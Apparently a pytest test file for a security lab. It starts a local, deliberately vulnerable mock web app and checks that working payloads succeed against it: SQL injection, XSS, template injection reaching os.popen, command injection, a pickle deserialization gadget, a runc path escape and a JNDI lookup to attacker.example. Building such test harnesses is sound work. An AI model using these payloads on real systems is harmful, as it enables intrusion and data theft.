import os, sys, threading, time, requests
import base64, pickle, subprocess

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

BASE = 'http://127.0.0.1:5055'
_SERVER_STARTED = False


def _start_server_once():
    global _SERVER_STARTED
    if _SERVER_STARTED:
        return
    _SERVER_STARTED = True
    from mock_targets.app import app, init_db
    init_db()
    threading.Thread(
        target=lambda: app.run(host='127.0.0.1', port=5055, debug=False,
                               use_reloader=False, threaded=True),
        daemon=True,
    ).start()
    time.sleep(1.5)


import pytest


@pytest.fixture(scope='module', autouse=True)
def mock_server():
    _start_server_once()
    yield


def test_sqli():
    r = requests.get(BASE + '/vulnerable/sqli', params={'search': "' UNION SELECT secret_token, role FROM users-- "})
    assert 'FLAG{' in r.text


def test_xss():
    requests.post(BASE + '/vulnerable/xss', data={'author': 't', 'content': "<script>alert('x')</script>"})
    r = requests.get(BASE + '/vulnerable/xss')
    assert "<script>alert('x')</script>" in r.text


def test_rce():
    r = requests.post(BASE + '/vulnerable/rce', data={'template': '{{7*7}}'})
    assert '49' in r.text


def test_acidrain():
    requests.post(BASE + '/vulnerable/acidrain/reset')
    n = 15
    barrier = threading.Barrier(n)
    results = []
    lock = threading.Lock()

    def worker():
        try:
            barrier.wait(timeout=10)
        except threading.BrokenBarrierError:
            return
        try:
            resp = requests.post(BASE + '/vulnerable/acidrain/apply_giftcard', timeout=10)
            with lock:
                results.append(resp)
        except Exception:
            pass

    threads = [threading.Thread(target=worker) for _ in range(n)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=20)

    success_count = 0
    for resp in results:
        if resp.status_code == 200:
            try:
                if resp.json().get('status') == 'success':
                    success_count += 1
            except Exception:
                pass
    assert success_count > 1


def test_xss_reflected():
    r = requests.get(BASE + '/vulnerable/xss_reflected', params={'q': "<script>alert('r')</script>"})
    assert "<script>alert('r')</script>" in r.text


def test_travel():
    requests.post(BASE + '/vulnerable/travel/entry', data={'title': 't', 'body': "<script>alert('t')</script>"})
    r = requests.get(BASE + '/vulnerable/travel/entry')
    assert "<script>alert('t')</script>" in r.text


def test_iris():
    r = requests.get(BASE + '/vulnerable/iris/note', params={'note': "<script>alert('i')</script>"})
    assert "<script>alert('i')</script>" in r.text


def test_peering():
    payload = "{{ cycler.__init__.__globals__.os.popen('echo PEER_OK').read() }}"
    r = requests.get(BASE + '/vulnerable/peering/render', params={'template': payload})
    assert 'PEER_OK' in r.text


def test_csrf():
    r = requests.get(BASE + '/vulnerable/csrf/run', params={'host': 'localhost; echo CSRF_OK'})
    assert 'CSRF_OK' in r.text


def test_ledgersmb():
    r = requests.get(BASE + '/vulnerable/ledgersmb/promote', params={'role': 'admin'})
    assert 'FLAG{' in r.text


def test_alfio():
    r = requests.get(BASE + '/vulnerable/alfio/config')
    assert 'FLAG{' in r.text


def test_symfony():
    class Gadget:
        def __reduce__(self):
            return (subprocess.check_output, (['echo', 'DESER_OK'],))

    b64 = base64.b64encode(pickle.dumps(Gadget())).decode()
    r = requests.post(BASE + '/vulnerable/symfony/deserialize', data={'data': b64})
    assert 'DESER_OK' in r.text


def test_gnuboard():
    r = requests.post(BASE + '/vulnerable/gnuboard/post',
                      data={'content': 'x', 'macro': "os.popen('echo GNU_OK').read()"})
    assert 'GNU_OK' in r.text


def test_runc():
    r = requests.get(BASE + '/vulnerable/runc/exec', params={'cwd': '/proc/self/fd/4/../../../'})
    assert 'FLAG{' in r.text


def test_hertzbeat():
    r = requests.get(BASE + '/vulnerable/hertzbeat/monitor',
                     params={'jndi_url': 'ldap://attacker.example/Exploit'})
    assert 'FLAG{' in r.text
